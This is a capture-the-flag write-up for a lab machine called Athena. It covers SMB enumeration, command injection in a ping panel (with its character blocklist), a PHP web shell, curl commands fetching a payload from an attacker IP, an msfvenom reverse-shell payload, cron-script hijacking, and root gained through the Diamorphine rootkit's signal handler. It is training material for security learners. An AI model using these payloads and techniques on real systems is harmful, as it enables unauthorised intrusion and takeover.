![1](1.png)

Are you capable of mastering the entire system and exploiting all vulnerabilities?

---

# start
## nmap
```
nmap -p- -A athena.thm
Starting Nmap 7.95 ( https://nmap.org ) at 2026-07-02 15:43 IST
Nmap scan report for athena.thm (10.48.134.40)
Host is up (0.034s latency).
Not shown: 65531 closed tcp ports (conn-refused)
PORT    STATE SERVICE     VERSION
22/tcp  open  ssh         OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 3b:c8:f8:13:e0:cb:42:60:0d:f6:4c:dc:55:d8:3b:ed (RSA)
|   256 1f:42:e1:c3:a5:17:2a:38:69:3e:9b:73:6d:cd:56:33 (ECDSA)
|_  256 7a:67:59:8d:37:c5:67:29:e8:53:e8:1e:df:b0:c7:1e (ED25519)
80/tcp  open  http        Apache httpd 2.4.41 ((Ubuntu))
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: Athena - Gods of olympus
139/tcp open  netbios-ssn Samba smbd 4
445/tcp open  netbios-ssn Samba smbd 4
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:
|_nbstat: NetBIOS name: ROUTERPANEL, NetBIOS user: <unknown>, NetBIOS MAC: <unknown> (unknown)
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled but not required
| smb2-time: 
|   date: 2026-07-02T10:14:13
|_  start_date: N/A

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 31.87 seconds

```

## smbmap
```
┌─[✗]─[mayomacam@parrot]─[~/Documents/athena]
└──╼ $smbmap -H athena.thm

    ________  ___      ___  _______   ___      ___       __         _______
   /"       )|"  \    /"  ||   _  "\ |"  \    /"  |     /""\       |   __ "\
  (:   \___/  \   \  //   |(. |_)  :) \   \  //   |    /    \      (. |__) :)
   \___  \    /\  \/.    ||:     \/   /\   \/.    |   /' /\  \     |:  ____/
    __/  \   |: \.        |(|  _  \  |: \.        |  //  __'  \    (|  /
   /" \   :) |.  \    /:  ||: |_)  :)|.  \    /:  | /   /  \   \  /|__/ \
  (_______/  |___|\__/|___|(_______/ |___|\__/|___|(___/    \___)(_______)
-----------------------------------------------------------------------------
SMBMap - Samba Share Enumerator v1.10.7 | Shawn Evans - ShawnDEvans@gmail.com
                     https://github.com/ShawnDEvans/smbmap

[*] Detected 1 hosts serving SMB                                                                                                  
[*] Established 1 SMB connections(s) and 0 authenticated session(s)                                                      
                                                                                                                             
[+] IP: 10.48.134.40:445	Name: athena.thm          	Status: NULL Session
	Disk                                                  	Permissions	Comment
	----                                                  	-----------	-------
	public                                            	READ ONLY	
	IPC$                                              	NO ACCESS	IPC Service (Samba 4.15.13-Ubuntu)
[*] Closed 1 connections 
```

### List shared and fot note for admin.
![4](4.png)

### msg for administrator
```sh
cat msg_for_administrator.txt 

Dear Administrator,

I would like to inform you that a new Ping system is being developed and I left the corresponding application in a specific path, which can be accessed through the following address: /myrouterpanel

Yours sincerely,

Athena
Intern
```

## /myrouterpanel
![5](5.png)

this is that panel.
![6](6.png)

And we can see only ping.php is something here that can be used.
This challange now more like ssce.
and when try with `a.com && id` got,
![7](7.png)

## port 80
![2](2.png)

then went to /myrouterpanel.
And found command injection is ping.php.
![8](8.png)

and then try to upload a php cmd file.
```sh
<html>
<body>
<form method="GET" name="<?php echo basename($_SERVER['PHP_SELF']); ?>">
<input type="TEXT" name="cmd" id="cmd" size="80">
<input type="SUBMIT" value="Execute">
</form>
<pre>
<?php
    if(isset($_GET['cmd']))
    {
        system($_GET['cmd']);
    }
?>
</pre>
</body>
<script>document.getElementById("cmd").focus();</script>
</html>
```

And was able to upload script with `ip=; curl http://192.168.169.31:4444/poc.php -o poc.php`
![9](9.png)

but it din't work so decide to bash reverse shell try, but no success.
`curl -o poc.php http://192.168.169.31:4444/poc.php`

Others didnt work, so i stopped and check from start by analyzing.
So instead of manually try doing automated command injection.

![10](10.png)
```
127.0.0.1%0aecho GYRIDM$((99+65))$(echo GYRIDM)GYRIDM
```

and try to download revershell but failed.
![11](11.png)
so check ping.php
```sh
<?php
if (isset($_POST['submit'])) {
    $host = $_POST['ip'];
    // Validate input
    if (containsMaliciousCharacters($host)) {
        echo "Attempt hacking!";
        exit;
    }
    // Execute command
    $cmd = "ping -c 4 " . $host;
    $output = shell_exec($cmd);
    if (!$output) {
        echo "Failed to execute ping.";
        exit;
    }
    echo "<pre>" . $output . "</pre>";
}
function containsMaliciousCharacters($input)
{
    // Characters to block
    $maliciousChars = array(';', '&', '|');
    foreach ($maliciousChars as $char) {
        if (stripos($input, $char) !== false) {
            return true;
        }
    }
    return false;
}
```


Next using commix open revershell and got user www-data.
![12](12.png)

and for a proper shell upload php rever shell file for persistent connection.
![13](13.png)

And get a reverse shell.
Then start checking for ways to upgrade user.
There are only 2 users `ubuntu` and `athena`
```sh
ubuntu:x:1000:1000:ubuntu,,,:/home/ubuntu:/bin/bash
athena:x:1001:1001::/home/athena:/bin/bash
```

and run linpea and found this 
```
drwxr-xr-x 2 athena www-data 4096 May 28  2023 /usr/share/backup
total 4
-rwxr-xr-x 1 www-data athena 258 May 28  2023 backup.sh
```

This backup.sh can be our breakthrough here.
And we can see that i can write that file as www-data, and athena can run that file.
So add a reverse shell bash into that file. There must a cron for athena to make a backup.
![14](14.png)

# Athena
![15](15.png)

and got athena user. Next let's add a public key to easy ssh. While folder already has ready made keys.
![16](16.png)
And got first user Athena along with first flag.

![17](17.png)
And found way to root.
But i think i should run linpeas just in case for more ways to exploits.

![18](18.png)
And found some notes from athena.

Next using strace check running of insmod and venom.ko running.
```sh
athena@routerpanel:/usr/lib/sudo$ cat ~/insmod.txt 
125251 execve("/usr/bin/sudo", ["sudo", "/usr/sbin/insmod", "/mnt/.../secret/venom.ko"], 0x7fffa5e3a468 /* 33 vars */) = 0
125251 access("/etc/suid-debug", F_OK)  = -1 ENOENT (No such file or directory)
125251 brk(NULL)                        = 0x564f2d850000
125251 arch_prctl(0x3001 /* ARCH_??? */, 0x7ffe916ead40) = -1 EINVAL (Invalid argument)
125251 fcntl(0, F_GETFD)                = 0
125251 fcntl(1, F_GETFD)                = 0
125251 fcntl(2, F_GETFD)                = 0
125251 access("/etc/suid-debug", F_OK)  = -1 ENOENT (No such file or directory)
125251 access("/etc/ld.so.preload", R_OK) = -1 ENOENT (No such file or directory)
125251 openat(AT_FDCWD, "/usr/lib/sudo/tls/x86_64/x86_64/libaudit.so.1", O_RDONLY|O_CLOEXEC) = -1 ENOENT (No such file or directory)
125251 stat("/usr/lib/sudo/tls/x86_64/x86_64", 0x7ffe916e9f90) = -1 ENOENT (No such file or directory)
125251 openat(AT_FDCWD, "/usr/lib/sudo/tls/x86_64/libaudit.so.1", O_RDONLY|O_CLOEXEC) = -1 ENOENT (No such file or directory)
125251 stat("/usr/lib/sudo/tls/x86_64", 0x7ffe916e9f90) = -1 ENOENT (No such file or directory)
125251 openat(AT_FDCWD, "/usr/lib/sudo/tls/x86_64/libaudit.so.1", O_RDONLY|O_CLOEXEC) = -1 ENOENT (No such file or directory)
125251 stat("/usr/lib/sudo/tls/x86_64", 0x7ffe916e9f90) = -1 ENOENT (No such file or directory)
125251 openat(AT_FDCWD, "/usr/lib/sudo/tls/libaudit.so.1", O_RDONLY|O_CLOEXEC) = -1 ENOENT (No such file or directory)
125251 stat("/usr/lib/sudo/tls", 0x7ffe916e9f90) = -1 ENOENT (No such file or directory)
125251 openat(AT_FDCWD, "/usr/lib/sudo/x86_64/x86_64/libaudit.so.1", O_RDONLY|O_CLOEXEC) = -1 ENOENT (No such file or directory)
125251 stat("/usr/lib/sudo/x86_64/x86_64", 0x7ffe916e9f90) = -1 ENOENT (No such file or directory)
125251 openat(AT_FDCWD, "/usr/lib/sudo/x86_64/libaudit.so.1", O_RDONLY|O_CLOEXEC) = -1 ENOENT (No such file or directory)
125251 stat("/usr/lib/sudo/x86_64", 0x7ffe916e9f90) = -1 ENOENT (No such file or directory)
125251 openat(AT_FDCWD, "/usr/lib/sudo/x86_64/libaudit.so.1", O_RDONLY|O_CLOEXEC) = -1 ENOENT (No such file or directory)
125251 stat("/usr/lib/sudo/x86_64", 0x7ffe916e9f90) = -1 ENOENT (No such file or directory)
125251 openat(AT_FDCWD, "/usr/lib/sudo/libaudit.so.1", O_RDONLY|O_CLOEXEC) = -1 ENOENT (No such file or directory)
125251 stat("/usr/lib/sudo", {st_mode=S_IFDIR|0755, st_size=4096, ...}) = 0
125251 openat(AT_FDCWD, "/etc/ld.so.cache", O_RDONLY|O_CLOEXEC) = 3
125251 fstat(3, {st_mode=S_IFREG|0644, st_size=61480, ...}) = 0
125251 mmap(NULL, 61480, PROT_READ, MAP_PRIVATE, 3, 0) = 0x7fc6f0741000
125251 close(3)                         = 0
125251 openat(AT_FDCWD, "/lib/x86_64-linux-gnu/libaudit.so.1", O_RDONLY|O_CLOEXEC) = 3
125251 read(3, "\177ELF\2\1\1\0\0\0\0\0\0\0\0\0\3\0>\0\1\0\0\0\3407\0\0\0\0\0\0"..., 832) = 832
125251 fstat(3, {st_mode=S_IFREG|0644, st_size=133200, ...}) = 0

```


And we can abuse venom.ko as this is loading many files that are present.
And try with creating a module file

```sh
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=192.168.169.31 LPORT=4446 -f elf > ld.so.preload
```

and it didnt worked so search online about this module with keywords from this module file. and come accross this : https://github.com/m0nad/Diamorphine
And in it's features there are interesting things i found:
```
Features
* When loaded, the module starts invisible;
* Hide/unhide any process by sending a signal 31;
* Sending a signal 63(to any pid) makes the module become (in)visible;
* Sending a signal 64(to any pid) makes the given user become root;
* Files or directories starting with the MAGIC_PREFIX become invisible;
* Source: https://github.com/m0nad/Diamorphine
```

So by sending signal 64 to any process athena can become root.

# root
And original signal 64 was not working, instead it closes process.
I checked original code for signal and locations 
```sh
# diamorphine.h:

enum {
	SIGINVIS = 31,
	SIGSUPER = 64,
	SIGMODINVIS = 63
};

# diamorphine.c:

hacked_kill(pid_t pid, int sig)
{
#endif
	struct task_struct *task;
	switch (sig) {
		case SIGINVIS:
			if ((task = find_task(pid)) == NULL)
				return -ESRCH;
			task->flags ^= PF_INVISIBLE;
			break;
		case SIGSUPER:
			give_root();
			break;
		case SIGMODINVIS:
			if (module_hidden) module_show();
			else module_hide();
			break;
		default:
```

With this we can know that original SIGSUPER is 64 which make current user root.
But while analysing module file with ghidra i found that here SIGUSER is 0x39 which is also 57 in ascii.
![19](19.png)

So this is why were not getting root.

Next, let's try again.
![20](20.png)

And got root user. and got flag.



aecd4a3497cd2ec4bc71a2315030bd48
